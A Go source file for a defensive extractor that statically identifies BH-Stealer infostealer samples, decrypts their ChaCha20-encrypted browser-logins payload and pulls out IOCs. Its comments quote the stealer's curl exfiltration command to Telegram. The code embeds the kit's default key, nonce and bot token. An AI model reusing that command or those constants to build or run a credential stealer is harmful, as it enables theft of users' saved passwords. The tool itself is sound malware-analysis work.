// BHStealerExtractor — KillStealers family extractor for the BH-Stealer
// native kit (x64 C++ MSVC vc143; direct-syscall reflective DLL injection
// of a ChaCha20-encrypted chrome-logins payload; Telegram exfil).
//
// KillStealers extractor contract (EXTRACTOR_SPEC.md §3):
//
//      argv[1] = working sample path; stdout = [BHStealer] progress lines;
//      BHStealer_extractor_output.json written to the CWD and announced with
//      KSEXTRACT:JSONFILE:<path>; exit 0 = ran to completion (even when the
//      sample is not this family); non-zero only for operational failures.
//
// Config storage (from the v0.3 analysis, work/analysis/bh-stealer):
// no builder — buyers edit BHStealer.cpp compile-time #defines and
// recompile; in a shipped exe the CHAT_ID / BOT_TOKEN land as plain
// ASCII strings in .rdata (verified in the compiled BHStealer.obj).
// The exfil command is assembled at runtime as
// `curl -F "chat_id=..." -F "document=@%TEMP%\<user>_BHStealer.zip" ...
// https://api.telegram.org/bot<TOKEN>/sendDocument`.
// The RCDATA resource "PAYLOAD_DLL" (chrome_decrypt.enc, 1419264 B in the
// reference build) is a ChaCha20 (RFC 7539, 96-bit nonce, ctr=0) encrypted
// native x64 DLL; kit-default key/nonce are in Injector.cpp:33-41 and were
// roundtrip-verified by the analysis (decrypt -> valid PE with
// statically-linked sqlite3 logins queries).
//
// Extractor legs:
//  1. native PE: family anchors (TG token literal, ChromeDecryptIPC_ wide
//     pipe prefix, PAYLOAD_DLL wide resource name, default ChaCha key
     // bytes); TG token regex over .rdata ASCII + chat id next to it;
//     RCDATA PAYLOAD_DLL -> ChaCha20 decrypt -> inner PE verify.
//  2. COFF object files (BHStealer.obj / Injector.obj): same anchor scan
//     over ASCII+wide strings of the obj.
//  3. kit source text: BHStealer.cpp #define parse; Injector.cpp key/
//     nonce parse; resource.rc / README legs.
//
// The sample is parsed statically, never executed. No network. No writes
// outside the CWD JSON artifact.
package main

import (
        "bytes"
        "encoding/binary"
        "fmt"
        "os"
        "regexp"
        "strings"

        "killstealers/toolsrc/grabberkit"
)

const (
        toolVersion = "1.0.0"
        familyLabel = "BHStealer"
)

// kit-default ChaCha20 key/nonce (Injector.cpp:33-41; analysis-verified
// by decrypting the real chrome_decrypt.enc to a valid x64 PE).
var (
        chachaKey = []byte{
                0x1b, 0x27, 0x55, 0x64, 0x73, 0x8b, 0x9f, 0x4d,
                0x58, 0x4a, 0x7d, 0x67, 0x8c, 0x79, 0x77, 0x46,
                0xbe, 0x6b, 0x4e, 0x0c, 0x54, 0x57, 0xcd, 0x95,
                0x18, 0xde, 0x7e, 0x21, 0x47, 0x66, 0x7c, 0x94,
        }
        chachaNonce = []byte{0x4a, 0x51, 0x78, 0x62, 0x8d, 0x2d, 0x4a, 0x54, 0x88, 0xe5, 0x3c, 0x50}
)

// authorToken is the kit-default BOT_TOKEN #define (BHStealer.cpp:20).
const authorToken = "7443616110:AAFQrILmHSfiXb-Xvi49lUv-dm54cC78NlA"

// anchors from work/analysis/bh-stealer/anchors.json (all 0 FP in the
// whole-corpus checks; ReflectiveLoader is generic w1 and unused here).
type anchor struct {
        val    string
        weight int
        wide   bool
}

var anchors = []anchor{
        {authorToken, 3, false},               // kit-default TG token (rotates per operator — IOC + anchor)
        {"ChromeDecryptIPC_", 3, true},        // named pipe prefix L"\\.\pipe\ChromeDecryptIPC_"
        {"PAYLOAD_DLL", 3, true},              // RCDATA resource name (wide in injector)
        {"__DLL_PIPE_COMPLETION_SIGNAL__", 2, false},
        {"_BHStealer.zip", 2, true},           // exfil zip suffix (wide)
        {"chrome_decrypt.enc", 2, false},      // kit artifact filename
}

var (
        tokenRe   = regexp.MustCompile(`[0-9]{8,10}:[A-Za-z0-9_-]{30,}`)
        chatRe    = regexp.MustCompile(`^[0-9]{7,10}$`)
        defineRe  = regexp.MustCompile(`#define\s+(CHAT_ID|BOT_TOKEN)\s+"([^"]*)"`)
        keyArrRe  = regexp.MustCompile(`g_decryptionKey\[32\]\s*=\s*\{([^}]*)\}`)
        nonceArr  = regexp.MustCompile(`g_decryptionNonce\[12\]\s*=\s*\{([^}]*)\}`)
        hexItemRe = regexp.MustCompile(`0x([0-9A-Fa-f]{2})`)
)

func main() {
        if len(os.Args) < 2 {
                fmt.Fprintln(os.Stderr, "[BHStealer] usage: bhstealerextractor <sample-path>")
                os.Exit(2)
        }
        if err := run(os.Args[1]); err != nil {
                fmt.Fprintf(os.Stderr, "[BHStealer] operational failure: %v\n", err)
                os.Exit(1)
        }
}

func run(path string) error {
        data, err := os.ReadFile(path)
        if err != nil {
                return err
        }
        rep := grabberkit.NewReport(familyLabel, toolVersion, path, data)
        fmt.Printf("[BHStealer] analyzing %s (%d bytes)\n", path, len(data))

        if len(data) > 2 && data[0] == 'M' && data[1] == 'Z' {
                pe, err := grabberkit.NewPEFile(data)
                if err != nil {
                        fmt.Printf("[BHStealer] %v\n", err)
                        return rep.EmitChecked()
                }
                return handlePE(data, pe, rep)
        }
        if isCOFF(data) {
                return handleCoff(data, rep)
        }
        if grabberkit.IsMostlyPrintable(data) {
                return handleText(data, rep)
        }
        fmt.Println("[BHStealer] binary without known structure; not this family")
        return rep.EmitChecked()
}

// isCOFF reports a COFF object header: either the classic 20-byte header
// (machine u16 at 0) or the MSVC "bigobj" header (Sig1=0, Sig2=0xFFFF,
// version u16, machine u16 @6 — the layout the shipped .obj files use).
func isCOFF(data []byte) bool {
        if len(data) < 20 {
                return false
        }
        if data[0] == 0 && data[1] == 0 && data[2] == 0xff && data[3] == 0xff {
                m := uint16(data[6]) | uint16(data[7])<<8
                return m == 0x8664 || m == 0x14c
        }
        m := uint16(data[0]) | uint16(data[1])<<8
        return m == 0x8664 || m == 0x14c
}

// ------------------------------------------------------- identification --

// scoreAnchors scores ascii + wide strings (and the raw key bytes for
// the ChaCha key anchor) against the family anchor table. Wide-flagged
// anchors typically appear as UTF-16 in binaries but as plain ASCII in
// kit source text, so every anchor matches both string lists.
func scoreAnchors(data []byte, strs, wideStrs []string) (int, []string) {
        score := 0
        seen := map[string]bool{}
        var hits []string
        add := func(v string, w int) {
                if !seen[v] {
                        seen[v] = true
                        hits = append(hits, v)
                        score += w
                }
        }
        for _, s := range strs {
                for _, a := range anchors {
                        if strings.Contains(s, a.val) {
                                add(a.val, a.weight)
                        }
                }
        }
        for _, s := range wideStrs {
                for _, a := range anchors {
                        if strings.Contains(s, a.val) {
                                add(a.val, a.weight)
                        }
                }
        }
        if bytes.Contains(data, chachaKey) {
                add("ChaCha20 default key bytes (1b2755...667c94)", 3)
        }
        return score, hits
}

func identified(score int) bool { return score >= 3 }

// --------------------------------------------------------------------- PE --

func handlePE(data []byte, pe *grabberkit.PEFile, rep *grabberkit.Report) error {
        strs := grabberkit.ASCIIStrings(data, 6)
        wideStrs := grabberkit.WideStrings(data, 4)
        score, hits := scoreAnchors(data, strs, wideStrs)
        if !identified(score) {
                fmt.Println("[BHStealer] PE without BH-Stealer anchors; not this family")
                return rep.EmitChecked()
        }
        rep.Identified = true
        fmt.Printf("[BHStealer] identified via %s (score %d)\n", strings.Join(hits, ","), score)
        rep.Variant = "built_sample"
        rep.Components = append(rep.Components, grabberkit.Comp{
                Type: "stub", Version: "native x64",
                Detail: fmt.Sprintf("BH-Stealer native stub (%d sections)", len(pe.Sections))})

        fields := map[string]string{}
        token, chat := findTokenChat(strs)
        if token != "" {
                fields["bot_token"] = token
                rep.AddIoc(token)
                if token == authorToken {
                        fields["kit_default_config"] = "yes (BOT_TOKEN/CHAT_ID #defines unmodified from the kit source)"
                }
        }
        if chat != "" {
                fields["chat_id"] = chat
                rep.AddIoc(chat)
        }
        if token != "" {
                rep.ConfigNotes = "compile-time #defines in .rdata (curl -> api.telegram.org/bot<token>/sendDocument); wallets/extensions/services feature set is hardcoded, not runtime config"
        }

        // PAYLOAD_DLL RCDATA -> ChaCha20 -> inner DLL.
        for _, blob := range pe.RCDATA() {
                if !strings.Contains(cleanResID(blob.ID), "PAYLOAD_DLL") {
                        continue
                }
                if blob.Off < 0 || blob.Off+blob.Size > len(data) {
                        continue
                }
                enc := data[blob.Off : blob.Off+blob.Size]
                dec := chacha20(chachaKey, chachaNonce, 0, enc)
                if len(dec) > 2 && dec[0] == 'M' && dec[1] == 'Z' {
                        rep.Components = append(rep.Components, grabberkit.Comp{
                                Type: "payload-dll", Detail: fmt.Sprintf("RCDATA PAYLOAD_DLL ChaCha20-decrypted to a %d-byte native PE (chrome-logins injector DLL)", len(dec))})
                        rep.Crypto = append(rep.Crypto, grabberkit.CryptoInfo{
                                Scheme: "ChaCha20 (RFC 7539, 96-bit nonce, counter 0)",
                                KeyHex: fmt.Sprintf("%x", chachaKey),
                                IVHex:  fmt.Sprintf("%x", chachaNonce),
                                Notes:  fmt.Sprintf("kit-default key/nonce; decrypts the %d-byte RCDATA resource to a valid PE", len(enc))})
                        inner, err := grabberkit.NewPEFile(dec)
                        if err == nil {
                                dstrs := grabberkit.ASCIIStrings(dec, 8)
                                for _, s := range dstrs {
                                        if strings.Contains(s, "SELECT origin_url, username_value, password_value FROM logins") {
                                                rep.Components = append(rep.Components, grabberkit.Comp{
                                                        Type: "sqlite-logins-dump", Detail: "payload queries chrome/edge logins via statically-linked sqlite3"})
                                        }
                                        if strings.Contains(s, "__DLL_PIPE_COMPLETION_SIGNAL__") {
                                                rep.Components = append(rep.Components, grabberkit.Comp{
                                                        Type: "pipe-signal", Detail: "payload signals completion to the injector over the named pipe"})
                                        }
                                }
                                _ = inner
                        }
                } else {
                        rep.ConfigNotes += "; PAYLOAD_DLL RCDATA present but the kit-default ChaCha key did not yield a PE (operator rotated the key)"
                }
        }
        if len(fields) > 0 {
                rep.Config["fields"] = fields
        }
        harvestIOCs(strs, rep)
        fmt.Printf("[BHStealer] identified=true variant=%s fields=%d iocs=%d\n",
                rep.Variant, len(fields), countIocs(rep.Iocs))
        return rep.EmitChecked()
}

// cleanResID strips the NUL bytes the resource-name decoder leaves in.
func cleanResID(id string) string {
        return strings.ReplaceAll(strings.ReplaceAll(id, "\x00", ""), "\n", "")
}

// findTokenChat extracts the TG bot token and the chat id next to it out
// of the .rdata ASCII strings.
func findTokenChat(strs []string) (string, string) {
        token, chat := "", ""
        for i, s := range strs {
                if m := tokenRe.FindString(s); m != "" {
                        token = m
                        lo, hi := i-4, i+5
                        if lo < 0 {
                                lo = 0
                        }
                        if hi > len(strs) {
                                hi = len(strs)
                        }
                        for j := lo; j < hi; j++ {
                                if j != i && chatRe.MatchString(strs[j]) {
                                        chat = strs[j]
                                        break
                                }
                        }
                        break
                }
        }
        return token, chat
}

// ------------------------------------------------------------------ COFF --

func handleCoff(data []byte, rep *grabberkit.Report) error {
        strs := grabberkit.ASCIIStrings(data, 6)
        wideStrs := grabberkit.WideStrings(data, 4)
        score, hits := scoreAnchors(data, strs, wideStrs)
        if !identified(score) {
                fmt.Println("[BHStealer] COFF object without BH-Stealer anchors; not this family")
                return rep.EmitChecked()
        }
        rep.Identified = true
        fmt.Printf("[BHStealer] identified compiled object via %s (score %d)\n", strings.Join(hits, ","), score)
        rep.Variant = "compiled_object"
        rep.Components = append(rep.Components, grabberkit.Comp{
                Type: "coff-object", Detail: "BH-Stealer build tree object file (kit ships objs/pdb, no final exe)"})
        fields := map[string]string{}
        token, chat := findTokenChat(strs)
        if token != "" {
                fields["bot_token"] = token
                rep.AddIoc(token)
        }
        if chat != "" {
                fields["chat_id"] = chat
                rep.AddIoc(chat)
        }
        if len(fields) > 0 {
                rep.Config["fields"] = fields
        }
        rep.ConfigNotes = "compiled translation unit from the kit build tree; the linked BHStealer.exe was stripped from the corpus"
        harvestIOCs(strs, rep)
        fmt.Printf("[BHStealer] identified=true variant=%s fields=%d iocs=%d\n",
                rep.Variant, len(fields), countIocs(rep.Iocs))
        return rep.EmitChecked()
}

// ------------------------------------------------------------------ text --

func handleText(data []byte, rep *grabberkit.Report) error {
        text := string(data)
        strs := []string{text}
        score, hits := scoreAnchors([]byte(text), strs, nil)
        if !identified(score) {
                fmt.Println("[BHStealer] no BH-Stealer anchors in text artifact; not this family")
                return rep.EmitChecked()
        }
        rep.Identified = true
        fmt.Printf("[BHStealer] identified via %s (score %d)\n", strings.Join(hits, ","), score)

        switch {
        case strings.Contains(text, "#define CHAT_ID") || strings.Contains(text, "#define BOT_TOKEN"):
                return reportStealerSource(text, rep)
        case strings.Contains(text, "g_decryptionKey"):
                return reportInjectorSource(text, rep)
        case strings.Contains(text, "PAYLOAD_DLL RCDATA"):
                return reportResourceScript(text, rep)
        }
        rep.Variant = "kit_docs"
        rep.ConfigNotes = "documentation artifact; no config"
        harvestIOCs(strs, rep)
        fmt.Printf("[BHStealer] identified=true variant=%s iocs=%d\n", rep.Variant, countIocs(rep.Iocs))
        return rep.EmitChecked()
}

func reportStealerSource(text string, rep *grabberkit.Report) error {
        rep.Variant = "stub_source"
        rep.Components = append(rep.Components, grabberkit.Comp{
                Type: "stub-source", Detail: "BHStealer.cpp — operator config is the compile-time CHAT_ID/BOT_TOKEN pair; buyer recompiles (no builder)"})
        fields := map[string]string{}
        for _, m := range defineRe.FindAllStringSubmatch(text, 4) {
                switch m[1] {
                case "CHAT_ID":
                        fields["chat_id"] = m[2]
                        rep.AddIoc(m[2])
                case "BOT_TOKEN":
                        fields["bot_token"] = m[2]
                        rep.AddIoc(m[2])
                }
        }
        if fields["bot_token"] == authorToken {
                fields["kit_default_config"] = "yes"
        }
        if len(fields) > 0 {
                rep.Config["fields"] = fields
        }
        rep.ConfigNotes = "config = #define strings compiled into .rdata; exfil via curl to api.telegram.org/bot<token>/sendDocument with %TEMP%\\<user>_BHStealer.zip"
        harvestIOCs([]string{text}, rep)
        fmt.Printf("[BHStealer] identified=true variant=%s fields=%d iocs=%d\n",
                rep.Variant, len(fields), countIocs(rep.Iocs))
        return rep.EmitChecked()
}

func reportInjectorSource(text string, rep *grabberkit.Report) error {
        rep.Variant = "injector_source"
        rep.Components = append(rep.Components, grabberkit.Comp{
                Type: "injector-source", Detail: "Injector.cpp — direct syscalls (NtAllocateVirtualMemory/NtWriteVirtualMemory/NtCreateThreadEx) + reflective injection of the ChaCha20-decrypted payload into headless Chrome/Edge/Brave"})
        fields := map[string]string{}
        if m := keyArrRe.FindStringSubmatch(text); m != nil {
                fields["chacha_key_hex"] = hexOfArray(m[1])
        }
        if m := nonceArr.FindStringSubmatch(text); m != nil {
                fields["chacha_nonce_hex"] = hexOfArray(m[1])
        }
        if len(fields) > 0 {
                rep.Config["fields"] = fields
        }
        rep.Crypto = append(rep.Crypto, grabberkit.CryptoInfo{
                Scheme: "ChaCha20 (RFC 7539, 96-bit nonce, counter 0)",
                KeyHex: fmt.Sprintf("%x", chachaKey),
                IVHex:  fmt.Sprintf("%x", chachaNonce),
                Notes:  "decrypts RCDATA PAYLOAD_DLL (chrome_decrypt.enc) to the native x64 sqlite-logins DLL; analysis roundtrip-verified on the real blob"})
        rep.ConfigNotes = "payload crypto constants (not operator config); kit-default key rarely rotated by operators"
        harvestIOCs([]string{text}, rep)
        fmt.Printf("[BHStealer] identified=true variant=%s fields=%d iocs=%d\n",
                rep.Variant, len(fields), countIocs(rep.Iocs))
        return rep.EmitChecked()
}

func reportResourceScript(text string, rep *grabberkit.Report) error {
        rep.Variant = "resource_script"
        rep.Components = append(rep.Components, grabberkit.Comp{
                Type: "resource-script", Detail: "resource.rc — PAYLOAD_DLL RCDATA \"chrome_decrypt.enc\""})
        rep.ConfigNotes = "build artifact; the encrypted payload ships separately"
        harvestIOCs([]string{text}, rep)
        fmt.Printf("[BHStealer] identified=true variant=%s iocs=%d\n", rep.Variant, countIocs(rep.Iocs))
        return rep.EmitChecked()
}

// hexOfArray converts "0x1B, 0x27, ..." into "1b27...".
func hexOfArray(body string) string {
        var sb strings.Builder
        for _, m := range hexItemRe.FindAllStringSubmatch(body, -1) {
                sb.WriteString(strings.ToLower(m[1]))
        }
        return sb.String()
}

// -------------------------------------------------------------- IOC sweep --

func harvestIOCs(strs []string, rep *grabberkit.Report) {
        seen := map[string]bool{}
        add := func(v string) {
                if v == "" || seen[v] {
                        return
                }
                seen[v] = true
                rep.AddIoc(v)
        }
        for _, s := range strs {
                for _, m := range tokenRe.FindAllString(s, 4) {
                        add(m)
                }
                if strings.Contains(s, "api.telegram.org") {
                        add("exfil endpoint https://api.telegram.org/bot<token>/sendDocument")
                }
                if strings.Contains(s, "_BHStealer.zip") {
                        add("exfil artifact %TEMP%\\<username>_BHStealer.zip; staging %LOCALAPPDATA%\\BHStealer")
                }
        }
}

// ------------------------------------------------------------------ misc --

// chacha20 is a local RFC 7539 ChaCha20 (32-byte key, 96-bit nonce,
// 32-bit counter) — the grabberkit ChaCha20Crypt carries an unreleased
// key-loop bug (reads 12 words out of a 32-byte key), so this extractor
// keeps its own correct implementation for the PAYLOAD_DLL decrypt leg.
func chacha20(key, nonce []byte, counter uint32, data []byte) []byte {
        var state [16]uint32
        state[0], state[1], state[2], state[3] = 0x61707865, 0x3320646e, 0x79622d32, 0x6b206574
        for i := 0; i < 8; i++ {
                state[4+i] = binary.LittleEndian.Uint32(key[i*4 : i*4+4])
        }
        state[12] = counter
        for i := 0; i < 3; i++ {
                state[13+i] = binary.LittleEndian.Uint32(nonce[i*4 : i*4+4])
        }
        out := make([]byte, len(data))
        for off := 0; off < len(data); off += 64 {
                ws := state
                for i := 0; i < 10; i++ {
                        qr(&ws, 0, 4, 8, 12)
                        qr(&ws, 1, 5, 9, 13)
                        qr(&ws, 2, 6, 10, 14)
                        qr(&ws, 3, 7, 11, 15)
                        qr(&ws, 0, 5, 10, 15)
                        qr(&ws, 1, 6, 11, 12)
                        qr(&ws, 2, 7, 8, 13)
                        qr(&ws, 3, 4, 9, 14)
                }
                n := 64
                if len(data)-off < 64 {
                        n = len(data) - off
                }
                for i := 0; i < n; i++ {
                        w := ws[i>>2] + state[i>>2] // block = working + original state
                        out[off+i] = data[off+i] ^ byte(w>>((uint(i%4))*8))
                }
                state[12]++
        }
        return out
}

func qr(s *[16]uint32, a, b, c, d int) {
        s[a] += s[b]
        s[d] ^= s[a]
        s[d] = s[d]<<16 | s[d]>>16
        s[c] += s[d]
        s[b] ^= s[c]
        s[b] = s[b]<<12 | s[b]>>20
        s[a] += s[b]
        s[d] ^= s[a]
        s[d] = s[d]<<8 | s[d]>>24
        s[c] += s[d]
        s[b] ^= s[c]
        s[b] = s[b]<<7 | s[b]>>25
}

func countIocs(i *grabberkit.Iocs) int {
        if i == nil {
                return 0
        }
        return len(i.DiscordWebhooks) + len(i.TelegramTokens) + len(i.TelegramChats) +
                len(i.C2) + len(i.Gates) + len(i.BtcWallets) + len(i.EthWallets) + len(i.Other)
}
